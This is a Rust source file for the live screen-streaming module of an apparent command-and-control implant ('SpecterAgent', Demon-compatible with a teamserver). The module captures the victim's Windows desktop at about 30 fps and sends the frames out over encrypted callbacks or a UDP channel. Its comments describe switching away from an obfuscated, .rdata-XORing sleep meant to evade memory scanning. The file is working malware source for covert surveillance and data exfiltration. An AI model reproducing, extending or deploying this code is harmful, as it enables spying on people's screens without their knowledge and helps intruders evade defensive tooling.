//! 2590 屏幕流命令与推流节拍（S11）。
//!
//! 分工：
//! - [`crate::screen::stream`] 只把桌面变成 `ScreenFrame`；
//! - 本模块决定「什么时候推、用哪条回调通道发、怎么停」。
//!
//! 推流期间**不走混淆睡眠**。Cronos 系列会在睡眠窗口里 XOR `.rdata`，
//! 而主循环此时仍在调 DXGI / Media Foundation；这些库会读全局字符串和
//! COM 表，读到被打乱的数据会直接崩。实时桌面与长时间混淆睡眠天然互斥，
//! 这里改为 33 ms 切片普通睡眠，保证 30 fps 节拍。
//!
//! 睡眠切片只负责「按时推帧」，不额外拉取任务；停止命令最迟在下一轮
//! `get_job` 被处理，延迟上限等于配置的 sleep 间隔。

use std::time::{Duration, Instant};

use red_cell_common::demon::DemonCommand;
use tracing::{info, warn};

use super::SpecterAgent;

/// 推流使用的回调通道。
///
/// legacy 与 ECDH 会话的发送函数不同，但 2590 帧格式完全一致；
/// 用枚举把差异收在发送点，避免两套推流代码漂移。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum ScreenTransport {
    /// 旧版 Demon AES-CTR 回调（`send_callback_raw`）。
    Legacy,
    /// ECDH 会话包（`ecdh_send_raw_callback`）。
    Ecdh,
}

/// 2590 载荷首字节：启动推流。
const SCREEN_ACTION_START: u8 = 1;

/// 2590 载荷首字节：停止推流。
const SCREEN_ACTION_STOP: u8 = 0;

/// 推流切片长度，单位毫秒。
///
/// 33 ms ≈ 30 fps；与编码器默认帧率对齐，避免一觉睡过两个采集周期。
const STREAM_SLICE_MS: u64 = 33;

/// 连续失败多少次后自动停流。
///
/// 按 33 ms 一拍计算，约 1 秒仍无恢复就停：继续重试只会刷日志、烧 CPU。
const MAX_CONSECUTIVE_SCREEN_FAILURES: u32 = 30;

/// 推流期间请求的高精度定时器周期，单位毫秒。
///
/// Windows 默认定时器粒度约 15.6 ms，会让「补睡到下一拍」多睡 6~7 ms，
/// 30 fps 实际只能跑到 24 fps。推流时把粒度压到 1 ms，停流后立即恢复。
#[cfg(windows)]
const STREAM_TIMER_PERIOD_MS: u32 = 1;

/// `timeBeginPeriod` 的成功返回码（WinMM 的 TIMERR_NOERROR）。
#[cfg(windows)]
const TIMERR_NOERROR: u32 = 0;

/// 2590 载荷解析后的动作。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ScreenAction {
    /// 启动推流。
    Start,
    /// 停止推流。
    Stop,
    /// 首字节缺失或不认识，整包忽略。
    Ignore,
}

/// 只读载荷首字节判断动作，其余字节保留给未来参数（码率、帧率等）。
fn parse_screen_action(payload: &[u8]) -> ScreenAction {
    match payload.first().copied() {
        Some(SCREEN_ACTION_START) => ScreenAction::Start,
        Some(SCREEN_ACTION_STOP) => ScreenAction::Stop,
        _ => ScreenAction::Ignore,
    }
}

/// 推流开始时请求 1 ms 系统定时器粒度。
///
/// 只调整当前进程的计时精度；系统不支持时返回非 0，推流仍可继续，
/// 只是帧率会回落到约 24 fps，不能因此中断画面。
#[cfg(windows)]
#[allow(unsafe_code)]
fn enable_high_resolution_timer() {
    // SAFETY: `timeBeginPeriod` 只接收一个整数周期，不持有指针，
    // 也不要求调用方维护任何资源；返回值按 WinMM 约定检查即可。
    let result = unsafe { windows::Win32::Media::timeBeginPeriod(STREAM_TIMER_PERIOD_MS) };
    if result == TIMERR_NOERROR {
        info!(period_ms = STREAM_TIMER_PERIOD_MS, "屏幕流已启用高精度定时器");
    } else {
        warn!(code = result, "屏幕流启用高精度定时器失败，帧率可能偏低");
    }
}

/// 推流结束时恢复系统默认定时器粒度。
#[cfg(windows)]
#[allow(unsafe_code)]
fn disable_high_resolution_timer() {
    // SAFETY: 与 `enable_high_resolution_timer` 成对调用，参数为同一整数周期。
    let result = unsafe { windows::Win32::Media::timeEndPeriod(STREAM_TIMER_PERIOD_MS) };
    if result != TIMERR_NOERROR {
        warn!(code = result, "屏幕流恢复默认定时器粒度失败");
    }
}

#[cfg(windows)]
use crate::screen::ScreenStreamer;

#[cfg(windows)]
impl SpecterAgent {
    /// 处理 2590 任务包；返回 `true` 表示该包已被本模块消费。
    ///
    /// 调用方必须在 `dispatch()` 之前调用：dispatch 不认识 2590，会回一个
    /// 「未知命令」错误，把这条控制命令当成失败。
    pub(super) fn handle_screen_command(
        &mut self,
        command_id: u32,
        request_id: u32,
        payload: &[u8],
    ) -> bool {
        if command_id != u32::from(DemonCommand::CommandScreenStream) {
            return false;
        }
        match parse_screen_action(payload) {
            ScreenAction::Start => self.start_screen_stream(request_id, payload),
            ScreenAction::Stop => self.stop_screen_stream(),
            ScreenAction::Ignore => warn!(
                payload_len = payload.len(),
                "屏幕流命令缺少有效动作字节（1=启动，0=停止），已忽略"
            ),
        }
        true
    }

    /// 创建推流管道。重复启动只记一条日志，不重建编码器。
    fn start_screen_stream(&mut self, request_id: u32, payload: &[u8]) {
        if self.screen_stream.is_some() {
            info!(request_id, "屏幕流已在运行，忽略重复启动");
            return;
        }

        match ScreenStreamer::new() {
            Ok(streamer) => {
                info!(
                    request_id,
                    width = streamer.width(),
                    height = streamer.height(),
                    hardware = streamer.is_hardware(),
                    encoder = streamer.encoder_name(),
                    bitrate_bps = streamer.bitrate_bps(),
                    "屏幕流已启动"
                );
                self.screen_stream = Some(streamer);
                self.screen_request_id = request_id;
                self.screen_error_streak = 0;
                // 只在真正开始推流后提升定时器精度，空闲轮询保持系统默认。
                enable_high_resolution_timer();
                // UDP 只是加速通道：建链失败会退回 2590 回调，不影响推流可用性。
                self.open_screen_udp(payload);
            }
            Err(error) => {
                warn!(request_id, %error, "屏幕流启动失败（采集器/编码器不可用）");
            }
        }
    }

    /// 尝试为本次推流建立 UDP 加速通道。
    ///
    /// 只有 ECDH 会话能提供与 teamserver 一致的 32 字节会话密钥：屏幕密钥
    /// 由它经 HKDF 派生，两端必须同源。Legacy 回调用的是 Demon AES key，
    /// 派生结果与 teamserver 侧注册表对不上，因此直接跳过并继续走回调。
    ///
    /// 载荷格式见 `docs/SCREEN-STREAM-PROTOCOL.md` §10：动作字节之后是
    /// 端口（大端 2 字节）与可选主机名。解析失败按「没给端点」处理，
    /// 让配置值与回调 URL 主机名接管。
    fn open_screen_udp(&mut self, payload: &[u8]) {
        let session_key = match self.ecdh_session.as_ref() {
            Some(session) => session.session_key,
            None => {
                info!("当前会话没有 ECDH 密钥，屏幕流继续走 TCP 回调");
                return;
            }
        };

        // 端点解析失败不是错误：主机名/端口都还有配置与回调 URL 两层兜底。
        let endpoint = super::screen_udp::parse_screen_endpoint(payload).unwrap_or((None, 0));
        self.screen_udp = super::screen_udp::ScreenUdpTransport::try_open(
            self.agent_id,
            &session_key,
            &self.config,
            endpoint,
        );
    }

    /// 丢弃推流管道。DXGI/MF 对象随 `drop` 释放，不需要额外清理步骤。
    fn stop_screen_stream(&mut self) {
        if self.screen_stream.take().is_some() {
            // 推流结束立刻恢复系统定时器精度，不影响 agent 的其他工作。
            disable_high_resolution_timer();
            info!(request_id = self.screen_request_id, "屏幕流已停止");
        }
        // UDP 通道随之关闭；关闭前打一条汇总，便于区分「链路丢包」与
        // 「采集/编码有问题」——前者看 NACK/重传/FEC，后者看失败计数。
        if let Some(udp) = self.screen_udp.take() {
            let stats = udp.stats();
            info!(
                datagrams_sent = stats.datagrams_sent,
                datagrams_received = stats.datagrams_received,
                datagrams_rejected = stats.datagrams_rejected,
                frames_sent = stats.frames_sent,
                frames_dropped = stats.frames_dropped,
                fec_recoveries = stats.fec_recoveries,
                nacks_sent = stats.nacks_sent,
                retransmits_sent = stats.retransmits_sent,
                idr_requests_received = stats.idr_requests_received,
                send_failures = udp.send_failures(),
                "屏幕 UDP 发端已关闭"
            );
        }
        self.screen_request_id = 0;
        self.screen_error_streak = 0;
    }

    /// 推进一拍采集/编码，并把产出的帧全部发出去。
    ///
    /// 没有新画面时 `pump()` 返回空列表，这是正常情况，不计失败。
    pub(super) async fn pump_and_send_screen(&mut self, transport: ScreenTransport) {
        // UDP 通道必须每一拍无条件推进：即使这一拍采集失败，NACK、保活包与
        // 对端的关键帧请求也要按时处理，否则对端会误判链路已断。
        let (keyframe_requested, send_failures) = match self.screen_udp.as_mut() {
            Some(udp) => {
                udp.pump();
                // 关键帧请求与发送失败累计必须在同一处取走：前者决定要不要补
                // IDR，后者决定编码前是否该丢帧，两者都只对本拍有意义。
                (udp.take_keyframe_request(), Some(udp.send_failures()))
            }
            // 没有 UDP 通道时明确传 None：TCP 路径没有发送失败测点，
            // 自适应码率必须关闭，不能把「无信号」当成链路健康。
            None => (false, None),
        };

        let pump_result = match self.screen_stream.as_mut() {
            Some(streamer) => {
                // 先喂背压信号再 pump：编码器必须在决定「这一拍要不要抓帧」
                // 之前就知道上一拍的链路状况。
                streamer.note_transport_pressure(send_failures);
                if keyframe_requested {
                    // 丢包后尽快恢复画面：立刻向编码器要一个 IDR，而不是等
                    // 下一帧自然关键帧（默认 GOP 可能长达数秒）。
                    if streamer.force_keyframe() {
                        info!("收到对端关键帧请求，已通知编码器生成 IDR");
                    } else {
                        warn!("收到对端关键帧请求，但被编码器节流拦下，下一拍重试");
                    }
                }
                // 统计整拍耗时：采集 + 转换 + 提交 + 取码流都算在内。
                let pump_start = Instant::now();
                let result = streamer.pump();
                streamer.record_pump_elapsed(pump_start.elapsed());
                result
            }
            None => return,
        };

        let frames = match pump_result {
            Ok(frames) => frames,
            Err(error) => {
                self.record_screen_failure(&format!("编码管道失败：{error}"));
                return;
            }
        };

        for frame in frames {
            let is_idr = frame.flags.is_keyframe();
            // 发送耗时单独统计：长连接失效、TLS 重建、网络抖动都会在这里体现。
            let send_start = Instant::now();
            let sent = if self.screen_udp.is_some() {
                // UDP 分支直接把裸载荷交给通道：分片、加密、FEC 与重传都在
                // `ScreenChannel` 内部完成。这里若再套 `encode()` 的 26 字节
                // 帧头，接收端会多解析一层直接判坏包。
                let queued = self
                    .screen_udp
                    .as_mut()
                    .is_some_and(|udp| udp.send_video_frame(&frame.payload, is_idr));
                if !queued {
                    // 单帧入队失败（内核发送队列满）只丢这一帧：接收端按序号
                    // 缺口触发 NACK / 关键帧请求，下一帧 IDR 就能恢复画面。
                    // 不能计入推流失败计数，否则队列抖动一次就会把整条 UDP
                    // 通道关掉、退回高延迟的 TCP 回调。
                    warn!(
                        frame_seq = frame.frame_seq,
                        bytes = frame.payload.len(),
                        "屏幕 UDP 帧入队失败，丢弃该帧"
                    );
                }
                true
            } else {
                match frame.encode() {
                    Ok(payload) => self.send_screen_payload(transport, &payload).await,
                    Err(error) => {
                        // 编码失败只丢这一帧：帧序号继续走，接收端按序号差值补关键帧。
                        warn!(frame_seq = frame.frame_seq, %error, "屏幕帧编码失败，丢弃该帧");
                        continue;
                    }
                }
            };
            if let Some(streamer) = self.screen_stream.as_mut() {
                streamer.record_send_elapsed(send_start.elapsed());
            }
            if !sent {
                self.record_screen_failure("屏幕帧发送失败");
                return;
            }
        }

        // 一整拍（含发送）都成功才清零，防止「偶尔成功一帧」掩盖持续故障。
        self.screen_error_streak = 0;
    }

    /// 按会话类型发送一帧；返回是否成功。
    ///
    /// 只服务 TCP 回调通道：UDP 加速通道在 [`Self::pump_and_send_screen`]
    /// 里直接把裸载荷交给 `screen_udp`，不会走到这里。
    async fn send_screen_payload(&mut self, transport: ScreenTransport, payload: &[u8]) -> bool {
        let command_id = u32::from(DemonCommand::CommandScreenStream);
        let request_id = self.screen_request_id;
        let result = match transport {
            ScreenTransport::Legacy => {
                self.send_callback_raw(command_id, request_id, payload).await.map(|_| ())
            }
            ScreenTransport::Ecdh => {
                self.ecdh_send_raw_callback(command_id, request_id, payload).await
            }
        };

        match result {
            Ok(()) => true,
            Err(error) => {
                warn!(bytes = payload.len(), %error, "屏幕帧发送失败");
                false
            }
        }
    }

    /// 记录一次失败；达到阈值就停流，避免无限重试。
    fn record_screen_failure(&mut self, reason: &str) {
        self.screen_error_streak = self.screen_error_streak.saturating_add(1);
        if self.screen_error_streak >= MAX_CONSECUTIVE_SCREEN_FAILURES {
            warn!(reason, failures = self.screen_error_streak, "屏幕流连续失败，自动停止推流");
            self.stop_screen_stream();
        } else {
            warn!(reason, failures = self.screen_error_streak, "屏幕流本次失败，下一拍重试");
        }
    }

    /// 睡眠 `delay_ms`：未推流时保持原混淆睡眠，推流时切成 33 ms 节拍推帧。
    pub(super) async fn sleep_with_stream(&mut self, delay_ms: u64, transport: ScreenTransport) {
        if self.screen_stream.is_none() {
            crate::sleep_obf::obfuscated_sleep(delay_ms, self.config.sleep_technique).await;
            return;
        }

        let deadline = Instant::now() + Duration::from_millis(delay_ms);
        let frame_budget = Duration::from_millis(STREAM_SLICE_MS);
        // 绝对节拍基准：每拍不是「固定再睡 33 ms」，而是补睡到下一个
        // 33 ms 边界。Windows 默认定时器粒度约 15.6 ms，相对睡眠 33 ms
        // 实际会睡到 ~46.8 ms（实测只有 22 fps）；按绝对时刻补睡能让
        // 超时的一拍在下一拍扣回，平均节拍稳定在 30 fps。
        let mut next_slice = Instant::now();
        loop {
            if Instant::now() >= deadline {
                break;
            }

            self.pump_and_send_screen(transport).await;

            if self.screen_stream.is_none() {
                // 推流已因故障或停止命令关闭；剩余睡眠仍要补满，维持心跳节拍。
                let now = Instant::now();
                if now < deadline {
                    tokio::time::sleep(deadline - now).await;
                }
                break;
            }

            next_slice += frame_budget;
            let now = Instant::now();
            if next_slice <= now {
                // 落后超过一拍（编码抖动/系统卡顿）：放弃补帧风暴，
                // 以当前时刻为新基准继续，避免堆积延迟。
                next_slice = now;
            }
            let deadline_left = deadline.saturating_duration_since(now);
            let sleep_for = next_slice.saturating_duration_since(now).min(deadline_left);
            if sleep_for.is_zero() {
                // 本拍已经超预算，让出执行权后立刻进入下一拍。
                tokio::task::yield_now().await;
            } else {
                // Tokio 定时器在 9 ms 级别会固定多睡 1.3~1.6 ms（本机实测）。
                // 本 agent 跑在 current_thread 运行时上，阻塞一个线程即阻塞全局；
                // 但这段 sleep 本身就是主循环本体，占住线程换 33 ms 准节拍是划算的。
                let sleep_start = Instant::now();
                std::thread::sleep(sleep_for);
                if let Some(streamer) = self.screen_stream.as_mut() {
                    streamer.record_sleep_elapsed(sleep_start.elapsed());
                }
            }
        }
    }
}

#[cfg(not(windows))]
impl SpecterAgent {
    /// 非 Windows 构建没有 DXGI/MF，2590 一律不认领（交给 dispatch 报不支持）。
    pub(super) fn handle_screen_command(
        &mut self,
        _command_id: u32,
        _request_id: u32,
        _payload: &[u8],
    ) -> bool {
        false
    }

    /// 非 Windows 构建退化为普通混淆睡眠。
    pub(super) async fn sleep_with_stream(&mut self, delay_ms: u64, _transport: ScreenTransport) {
        crate::sleep_obf::obfuscated_sleep(delay_ms, self.config.sleep_technique).await;
    }

    /// 非 Windows 构建没有推流管道，空实现。
    pub(super) async fn pump_and_send_screen(&mut self, _transport: ScreenTransport) {}
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_start_and_stop_actions() {
        assert_eq!(parse_screen_action(&[SCREEN_ACTION_START]), ScreenAction::Start);
        assert_eq!(parse_screen_action(&[SCREEN_ACTION_STOP]), ScreenAction::Stop);
    }

    #[test]
    fn ignores_empty_or_unknown_action_bytes() {
        assert_eq!(parse_screen_action(&[]), ScreenAction::Ignore);
        assert_eq!(parse_screen_action(&[2]), ScreenAction::Ignore);
        // 首字节决定动作，后续参数不影响解析结果。
        assert_eq!(parse_screen_action(&[SCREEN_ACTION_START, 9, 9]), ScreenAction::Start);
    }
}
